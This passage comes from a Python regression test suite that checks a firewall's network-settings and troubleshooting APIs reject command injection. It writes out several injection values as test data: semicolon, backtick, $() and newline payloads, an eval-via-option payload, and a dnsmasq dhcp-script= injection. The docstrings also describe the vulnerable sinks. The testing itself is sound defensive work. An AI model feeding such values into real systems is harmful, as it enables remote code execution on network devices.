    def test_804_runts_CONNECTIVITY_valid(self):
        """
        Verify CONNECTIVITY command works correctly with valid arguments.
        """
        args = {
            "DNS_TEST_HOST": "updates.edge.arista.com",
            "TCP_TEST_HOST": "updates.edge.arista.com"
        }
        run_valid_test("CONNECTIVITY", args)

    def test_805_runts_REACHABLE_HOST_exploit(self):
        """
        Verify REACHABLE command blocks exploit attempts in HOST argument.
        """
        args = {"HOST": "8.8.8.8"}
        run_exploit_test("REACHABLE", args, "HOST")

    def test_806_runts_REACHABLE_valid(self):
        """
        Verify REACHABLE command works correctly with valid arguments.
        """
        args = {"HOST": "8.8.8.8"}
        run_valid_test("REACHABLE", args)

    def test_807_runts_DNS_HOST_exploit(self):
        """
        Verify DNS command blocks exploit attempts in HOST argument.
        """
        args = {"HOST": "www.google.com"}
        run_exploit_test("DNS", args, "HOST")

    def test_808_runts_DNS_valid(self):
        """
        Verify DNS command works correctly with valid arguments.
        """
        args = {"HOST": "www.google.com"}
        run_valid_test("DNS", args)

    def test_809_runts_CONNECTION_HOST_exploit(self):
        """
        Verify CONNECTION command blocks exploit attempts in HOST argument.
        """
        args = {"HOST": "www.google.com", "HOST_PORT": "80"}
        run_exploit_test("CONNECTION", args, "HOST")

    def test_810_runts_CONNECTION_HOST_PORT_exploit(self):
        """
        Verify CONNECTION command blocks exploit attempts in HOST_PORT argument.
        """
        args = {"HOST": "www.google.com", "HOST_PORT": "80"}
        run_exploit_test("CONNECTION", args, "HOST_PORT")

    def test_811_runts_CONNECTION_valid(self):
        """
        Verify CONNECTION command works correctly with valid arguments.
        """
        args = {"HOST": "www.google.com", "HOST_PORT": "80"}
        run_valid_test("CONNECTION", args)

    def test_812_runts_PATH_HOST_exploit(self):
        """
        Verify PATH command blocks exploit attempts in HOST argument.
        """
        args = {"HOST": "www.google.com", "PROTOCOL": "I"}
        run_exploit_test("PATH", args, "HOST")

    def test_813_runts_PATH_PROTOCOL_exploit(self):
        """
        Verify PATH command blocks exploit attempts in PROTOCOL argument.
        """
        args = {"HOST": "www.google.com", "PROTOCOL": "U"}
        run_exploit_test("PATH", args, "PROTOCOL")

    def test_814_runts_PATH_valid(self):
        """
        Verify PATH command works correctly with valid arguments.
        """
        args = {"HOST": "www.google.com", "PROTOCOL": "I"}
        run_valid_test("PATH", args)

    def test_815_runts_DOWNLOAD_URL_exploit(self):
        """
        Verify DOWNLOAD command blocks exploit attempts in URL argument.
        """
        args = {"URL": "http://cachefly.cachefly.net/5mb.test"}
        run_exploit_test("DOWNLOAD", args, "URL")

    def test_816_runts_DOWNLOAD_valid(self):
        """
        Verify DOWNLOAD command works correctly with valid arguments.
        """
        args = {"URL": "http://cachefly.cachefly.net/5mb.test"}
        run_valid_test("DOWNLOAD", args)

    def test_817_runts_TRACE_basic_exploit_each_arg(self):
        """
        Verify TRACE (basic mode) blocks exploit attempts in all string arguments.
        """
        base_args = {
            "TIMEOUT": "10",
            "HOST": "any",
            "INTERFACE": get_iface(),
            "FILENAME": "test.pcap",
            "TRACE_ARGUMENTS": "-n -s 23456",
            "MODE": "basic"
        }
        for arg in ["TIMEOUT", "HOST", "INTERFACE", "FILENAME", "TRACE_ARGUMENTS"]:
            with self.subTest(argument=arg):
                run_exploit_test("TRACE", base_args, arg)

    def test_818_runts_TRACE_basic_valid(self):
        """
        Verify TRACE (basic mode) works correctly with valid arguments.
        """
        base_args = {
            "TIMEOUT": "10",
            "HOST": "any",
            "INTERFACE": get_iface(),
            "FILENAME": "test.pcap",
            "TRACE_ARGUMENTS": "-n -s 23456",
            "MODE": "basic"
        }
        run_valid_test("TRACE", base_args)

    def test_819_runts_TRACE_advanced_exploit_each_arg(self):
        """
        Verify TRACE (advanced mode) blocks exploit attempts in all string arguments.
        """
        base_args = {
            "TIMEOUT": "10",
            "HOST": "any",
            "INTERFACE": get_iface(),
            "FILENAME": "test.pcap",
            "TRACE_ARGUMENTS": "-n -s 23456",
            "MODE": "advanced"
        }
        for arg in ["TIMEOUT", "HOST", "INTERFACE", "FILENAME", "TRACE_ARGUMENTS"]:
            with self.subTest(argument=arg):
                run_exploit_test("TRACE", base_args, arg)

    def test_820_runts_TRACE_advanced_valid(self):
        """
        Verify TRACE (advanced mode) works correctly with valid arguments.
        """
        base_args = {
            "TIMEOUT": "10",
            "HOST": "any",
            "INTERFACE": get_iface(),
            "FILENAME": "test.pcap",
            "TRACE_ARGUMENTS": "-n -s 23456",
            "MODE": "advanced"
        }
        run_valid_test("TRACE", base_args)

    def test_821_runts_TRACE_canonical_argument_and_blank_interface(self):
        """
        Verify the canonical tcpdump argument key is accepted and an unused
        blank interface is accepted in advanced mode.
        """
        args = {
            "TIMEOUT": "5",
            "MODE": "advanced",
            "HOST": "any",
            "HOST_PORT": "",
            "INTERFACE": "",
            "FILENAME": "test-canonical-args.pcap",
            "TRACE_ARGUMENTS": "-n -s 23456",
        }
        run_valid_test("TRACE", args)

    def test_822_runts_TRACE_duplicate_argument_names_rejected(self):
        """
        Supplying both the old and Vue argument names must not make their
        iteration order choose which tcpdump argument value is used.
        """
        args = {
            "TIMEOUT": "1",
            "MODE": "advanced",
            "HOST": "any",
            "HOST_PORT": "",
            "INTERFACE": get_iface(),
            "FILENAME": "test-vue-alias.pcap",
            "TRACE_ARGUMENTS": "-n -s 23456",
            "TCPDUMP_ARGUMENTS": "-n -s 23456",
        }
        with pytest.raises(JSONRPCException) as error:
            global_functions.uvmContext.networkManager().runTroubleshooting("TRACE", args)
        assert "Duplicate argument in troubleshooting request for TRACE" in troubleshooting_rpc_error_text(error.value)

    def test_823_runts_TRACE_legacy_argument_alias_blocks_exploits(self):
        """
        Verify the legacy argument alias receives the same security validation
        as TRACE_ARGUMENTS.
        """
        base_args = {
            "TIMEOUT": "10",
            "HOST": "any",
            "INTERFACE": get_iface(),
            "FILENAME": "test.pcap",
            "TCPDUMP_ARGUMENTS": "-n -s 23456",
            "MODE": "advanced"
        }
        run_exploit_test("TRACE", base_args, "TCPDUMP_ARGUMENTS")

    def test_824_runts_TRACE_legacy_argument_alias_valid(self):
        """
        Keep compatibility for callers still using the former Vue argument key.
        """
        args = {
            "TIMEOUT": "5",
            "MODE": "advanced",
            "FILENAME": "test-legacy-alias.pcap",
            "TCPDUMP_ARGUMENTS": "-n -s 23456",
        }
        run_valid_test("TRACE", args)

    def test_825_runts_TRACE_legacy_alias_forbidden_tcpdump_flag_rejected(self):
        """
        Verify the legacy alias reaches tcpdump flag validation, not just the
        general argument allowlist.
        """
        args = {
            "TIMEOUT": "5",
            "MODE": "advanced",
            "FILENAME": "test-legacy-alias.pcap",
            "TCPDUMP_ARGUMENTS": "-n -z",
        }
        with pytest.raises(JSONRPCException) as error:
            global_functions.uvmContext.networkManager().runTroubleshooting("TRACE", args)
        assert "Invalid arguments for troubleshooting command TRACE" in troubleshooting_rpc_error_text(error.value)

    def test_081_static_route_nexthop_injection_blocked(self):
        """
        Verify that shell metacharacters in static route nextHop fields
        are rejected by @SafeCheck at the JSON-RPC boundary.

        StaticRoute.nextHop is annotated @SafeCheck({IP_OR_CIDR, INTERFACE})
        by NGFW-15741. The redesigned validator is fail-fast: setNetworkSettings
        raises SafeCheckValidationException (JSON-RPC code 490) on a malicious
        nextHop, so the value never reaches route_manager.py and the generated
        route script at /etc/untangle/post-network-hook.d/030-routes is never
        even rewritten with the bad value.

        REWRITTEN: original test pushed all 3 payloads in one settings batch
        and then grepped the script for "echo MARKER" lines. With fail-fast,
        the FIRST payload aborts setNetworkSettings — so no two-route batch is
        possible. This rewrite pushes each payload separately, asserts each is
        rejected, and verifies the previously stored staticRoutes list is
        unchanged (no partial-apply).
        """
        payloads = [
            "8.8.8.8\necho NEWLINE_INJECT",
            "8.8.8.8; echo SEMICOLON_INJECT",
            "`echo BACKTICK_INJECT`",
        ]

        try:
            baseline_routes = copy.deepcopy(orig_netsettings['staticRoutes']['list'])
            for idx, nexthop in enumerate(payloads):
                bad_settings = copy.deepcopy(orig_netsettings)
                route = create_route_rule("192.168.99.0", 24 + idx, nexthop)
                route["ruleId"] = 900 + idx
                bad_settings['staticRoutes']['list'].insert(0, route)

                with pytest.raises(Exception):
                    global_functions.uvmContext.networkManager().setNetworkSettings(bad_settings)

                # Stored staticRoutes list must equal the original — the
                # rejected setNetworkSettings cannot partially-apply.
                current_routes = global_functions.uvmContext.networkManager() \
                    .getNetworkSettings()['staticRoutes']['list']
                assert current_routes == baseline_routes, (
                    f"NGFW-15741: staticRoutes list mutated despite SafeCheckValidator "
                    f"rejection of nextHop={nexthop!r}. "
                    f"Stored: {current_routes!r}, expected: {baseline_routes!r}"
                )
        finally:
            global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)

    def test_082_interface_mapping_v_eval_injection_blocked(self):
        """
        Verify interface-mapping.sh rejects the -v eval-arbitrary-code
        option instead of running it (NGFW-15705 / Vuln 2).

        Pre-fix: getopts spec is "d:i:l:t:r:v:" and the case arm
        `v) eval "${OPTARG}"` runs the injected `touch` -> marker file
        appears -> test FAILS, vulnerability confirmed.

        Post-fix: -v is removed from getopts spec, getopts rejects it as
        an unknown option, no eval runs -> marker absent -> test PASSES.
        """
        script = "/usr/share/untangle/bin/interface-mapping.sh"
        exploit_marker = "/tmp/interface-mapping-eval-injection-test"

        if os.path.exists(exploit_marker):
            os.remove(exploit_marker)

        # -t true puts the script into TEST mode (no real `ip link set`
        # operations), making the test side-effect-free regardless of the
        # host NIC layout.
        subprocess.call(
            [script, "-t", "true", "-v", "touch " + exploit_marker],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

        assert not os.path.exists(exploit_marker), \
            "interface-mapping.sh -v executed shell payload via eval! " \
            + exploit_marker + " should not exist"

    def test_083_static_route_nexthop_notification_injection_blocked(self):
        """
        Future-proof regression for NGFW-15705 / Vuln 4: ensure that even
        with a SafeCheckValidator-bypass payload, NotificationManager's
        testRoutesToReachableAddresses cannot reach a shell.

        Defense layers (any one being broken is caught here):
          1. SafeCheckValidator at JSON-RPC ingress — under NGFW-15741 this
             is the typed @SafeCheck({IP_OR_CIDR, INTERFACE}) on
             StaticRoute.nextHop. The historical `8.8.8.8;'cmd'` bypass
             ALSO fails this (programmatic IP_OR_CIDR rejects, INTERFACE
             regex rejects ';'). setNetworkSettings now raises 490 at the
             RPC boundary, so the value never reaches sync-settings.
          2. StaticRoute.getToAddr() anchored Pattern.matches dotted-quad
             (gates the exec sites at NotificationManagerImpl:910/916/917).
          3. Post-fix: call-site IP regex + execCommand(argv) so even a
             nextHop containing shell chars cannot expand through /bin/sh.

        REWRITTEN: under the redesigned validator, layer 1 alone rejects
        the bypass payload at setNetworkSettings. We assert that the RPC
        throws AND, defense-in-depth, that the historical sentinel file
        never appears even if a future regex regression lets a payload
        slip through to layers 2/3.
        """
        exploit_marker = "/tmp/static-route-nexthop-notif-injection-test"
        if os.path.exists(exploit_marker):
            os.remove(exploit_marker)

        bypass_payload = "8.8.8.8;'touch " + exploit_marker + "'"

        try:
            malicious_settings = copy.deepcopy(orig_netsettings)
            route = create_route_rule("192.168.99.0", 24, bypass_payload)
            route["ruleId"] = 990
            malicious_settings['staticRoutes']['list'].insert(0, route)

            # Layer 1 — typed @SafeCheck on StaticRoute.nextHop must reject.
            with pytest.raises(Exception):
                global_functions.uvmContext.networkManager().setNetworkSettings(malicious_settings)

            # Trigger the notification cycle anyway — layers 2/3 must also
            # hold. (No bad route was inserted, so nothing should fire, but
            # this guards against partial-apply regressions.)
            global_functions.uvmContext.notificationManager().getNotifications()
            time.sleep(1)

            assert not os.path.exists(exploit_marker), \
                "Notification reachability check shell-injected via " \
                "nextHop bypass payload! " + exploit_marker + " should not exist"
        finally:
            global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)
            if os.path.exists(exploit_marker):
                os.remove(exploit_marker)

    def test_084_safecheck_interface_settings_fields(self):
        """Verify NGFW-15768 @SafeCheck annotations on InterfaceSettings.

        Retained fields (TIER B RCE-class):
          - v4PPPoERootDev       (INTERFACE)        sink: /etc/network/interfaces pre-up
          - v4PPPoEUsername      (USERNAME_OR_EMAIL) sink: /etc/ppp/peers/* connect=
          - dhcpDnsOverride      (IP_OR_CIDR_LIST)  sink: dnsmasq dhcp-script=

        Per-field RCE audit (2026-05-20) dropped:
          - v4PPPoEPassword (pap-secrets data, no exec directives)
          - wirelessSsid / wirelessPassword / wirelessCountryCode (hostapd.conf
            has no exec directives)
        """
        netsettings_before = global_functions.uvmContext.networkManager().getNetworkSettings()
        try:
            positive = copy.deepcopy(netsettings_before)
            iface = positive["interfaces"]["list"][0]
            iface["v4PPPoERootDev"]  = "eth0"
            iface["v4PPPoEUsername"] = "pppoe_user"
            iface["dhcpDnsOverride"] = "8.8.8.8, 1.1.1.1"
            global_functions.uvmContext.networkManager().setNetworkSettings(positive)

            # USERNAME_OR_EMAIL accepts email-format PPPoE usernames (ALPHANUM rejected '@').
            # ~32% of real-world PPPoE deployments use user@isp.com format (BT, CenturyLink, DTAG).
            iface = positive["interfaces"]["list"][0]
            iface["v4PPPoEUsername"] = "user@isp.com"
            global_functions.uvmContext.networkManager().setNetworkSettings(positive)
            saved_iface = global_functions.uvmContext.networkManager().getNetworkSettings()["interfaces"]["list"][0]
            assert saved_iface["v4PPPoEUsername"] == "user@isp.com", (
                "NGFW-15768: USERNAME_OR_EMAIL failed to accept email-format PPPoE "
                f"username; got {saved_iface['v4PPPoEUsername']!r}"
            )

            baseline = global_functions.uvmContext.networkManager().getNetworkSettings()
            negative_payloads = {
                "v4PPPoERootDev":  "eth0; touch /tmp/x",
                "v4PPPoEUsername": "user`id`",
                "dhcpDnsOverride": "8.8.8.8\ndhcp-script=/tmp/x",
            }
            for field, payload in negative_payloads.items():
                bad = copy.deepcopy(baseline)
                bad["interfaces"]["list"][0][field] = payload
                with pytest.raises(Exception):
                    global_functions.uvmContext.networkManager().setNetworkSettings(bad)
                current_iface = global_functions.uvmContext.networkManager() \
                    .getNetworkSettings()["interfaces"]["list"][0]
                expected = baseline["interfaces"]["list"][0].get(field)
                assert current_iface.get(field) == expected, (
                    f"NGFW-15768: InterfaceSettings.{field} mutated despite "
                    f"SafeCheckValidator rejection. Stored: "
                    f"{current_iface.get(field)!r}, expected: {expected!r}"
                )
        finally:
            global_functions.uvmContext.networkManager().setNetworkSettings(netsettings_before)

    def test_085_safecheck_dns_dhcp_entries(self):
        """Verify NGFW-15768 @SafeCheck annotations on Phase 2 DNS/DHCP entry POJOs.

        Fields covered (TIER B - dnsmasq config-file injection RCE):
          - DnsLocalServer.domain         (HOSTNAME)
          - DhcpStaticEntry.macAddress    (MAC_ADDRESS)
          - DhcpStaticEntry.description   (SIMPLE_TEXT + exact literal allowlist)
          - DhcpRelay.description         (SIMPLE_TEXT + exact literal allowlist)

        All sinks land in /etc/dnsmasq.conf or /etc/dnsmasq.d/* where dnsmasq's
        dhcp-script= / dhcp-luascript= / lease-change-script= directives trigger
        shell exec. Newline injection in any field is RCE.
        """
        netsettings_before = global_functions.uvmContext.networkManager().getNetworkSettings()
        try:
            # Positive: each entry type round-trips with a valid value.
            positive = copy.deepcopy(netsettings_before)
            positive.setdefault("dnsSettings", {"javaClass": "com.untangle.uvm.network.DnsSettings"})
            positive["dnsSettings"].setdefault("localServers", {"javaClass": "java.util.LinkedList", "list": []})
            positive["dnsSettings"]["localServers"]["list"] = [{
                "javaClass": "com.untangle.uvm.network.DnsLocalServer",
                "domain":      "internal.example.com",
                "localServer": "10.0.0.53",
            }]
            positive.setdefault("staticDhcpEntries", {"javaClass": "java.util.LinkedList", "list": []})
            positive["staticDhcpEntries"]["list"] = [{
                "javaClass":   "com.untangle.uvm.network.DhcpStaticEntry",
                "macAddress":  "aa:bb:cc:dd:ee:ff",
                "address":     "10.0.0.100",
                "description": "Office printer",
            }]
            positive.setdefault("dhcpRelays", {"javaClass": "java.util.LinkedList", "list": []})
            positive["dhcpRelays"]["list"] = [{
                "javaClass":     "com.untangle.uvm.network.DhcpRelay",
                "enabled":       False,
                "description":   "Branch office relay",
                "rangeStart":    "10.1.0.100",
                "rangeEnd":      "10.1.0.200",
                "leaseDuration": 86400,
                "gateway":       "10.1.0.1",
                "prefix":        24,
                "dns":           "8.8.8.8",
            }]
            global_functions.uvmContext.networkManager().setNetworkSettings(positive)
            baseline = global_functions.uvmContext.networkManager().getNetworkSettings()

            # Only the exact compatibility literals bypass SIMPLE_TEXT.
            description_collections = ("staticDhcpEntries", "dhcpRelays")
            for collection in description_collections:
                for description in ("[no description]", "*"):
                    allowed = copy.deepcopy(baseline)
                    allowed[collection]["list"][0]["description"] = description
                    global_functions.uvmContext.networkManager().setNetworkSettings(allowed)
                    saved = global_functions.uvmContext.networkManager().getNetworkSettings()
                    assert saved[collection]["list"][0]["description"] == description, (
                        f"{collection}.description failed to round-trip exact "
                        f"allowlist value {description!r}"
                    )
                    baseline = saved

            # Negative: newline-injected dhcp-script= payload is rejected for each field.
            INJECT = "\ndhcp-script=/tmp/evil"
            negative_cases = [
                ("dnsSettings.localServers.0.domain",      "evil" + INJECT),
                ("staticDhcpEntries.0.macAddress",          "aa:bb:cc:dd:ee:ff" + INJECT),
                ("staticDhcpEntries.0.description",         "evil" + INJECT),
                ("dhcpRelays.0.description",                "evil" + INJECT),
            ]
            # The allowlist does not accept patterns or literals with appended text.
            negative_cases.extend(
                (f"{collection}.0.description", description)
                for collection in description_collections
                for description in ("**", "[no description] extra")
            )
            for path, payload in negative_cases:
                bad = copy.deepcopy(baseline)
                # Navigate the dotted path and set the leaf.
                node = bad
                parts = path.split(".")
                for p in parts[:-1]:
                    if p.isdigit():
                        node = node["list"][int(p)]
                    else:
                        node = node[p]
                node[parts[-1]] = payload
                with pytest.raises(Exception):
                    global_functions.uvmContext.networkManager().setNetworkSettings(bad)
        finally:
            global_functions.uvmContext.networkManager().setNetworkSettings(netsettings_before)

    def test_086_safecheckparam_config_hostname_domain(self):
        """ConfigManagerImpl.setHostName / setDomainName (HOSTNAME).

        Both methods land in NetworkSettings.hostName/domainName, which sync-
        settings writes into /etc/hosts and /etc/hostname. The HOSTNAME
        SafeType rejects shell metachars (e.g. ';reboot', backticks, '$()').
        """
        cfg_mgr = global_functions.uvmContext.configManager()
        # Snapshot current hostname/domain so we can restore after the
        # positive case.
        orig_hostname = cfg_mgr.getHostName().get("HostName")
        orig_domain   = cfg_mgr.getDomainName().get("DomainName")
        try:
            # INVALID — semicolon should be rejected before any state change.
            with pytest.raises(Exception):
                cfg_mgr.setHostName("firewall;reboot")
            with pytest.raises(Exception):
                cfg_mgr.setHostName("firewall`id`.example.com")
            # Verify hostname did NOT change.
            assert cfg_mgr.getHostName().get("HostName") == orig_hostname

            # INVALID — domainName injection rejected.
            with pytest.raises(Exception):
                cfg_mgr.setDomainName("example.com$(id)")
            assert cfg_mgr.getDomainName().get("DomainName") == orig_domain

            # VALID — well-formed hostname/domain match HOSTNAME regex.
            cfg_mgr.setHostName("ats-firewall")
            assert cfg_mgr.getHostName().get("HostName") == "ats-firewall"
            cfg_mgr.setDomainName("ats.example.com")
            assert cfg_mgr.getDomainName().get("DomainName") == "ats.example.com"
        finally:
            # Restore initial values regardless of outcome.
            if orig_hostname:
                cfg_mgr.setHostName(orig_hostname)
            if orig_domain:
                cfg_mgr.setDomainName(orig_domain)

    @classmethod
    def final_extra_tear_down(cls):
        # Restore original settings to return to initial settings
        # print("orig_netsettings <%s>" % orig_netsettings)
        global_functions.uvmContext.networkManager().setNetworkSettings(orig_netsettings)


test_registry.register_module("network", NetworkTests)
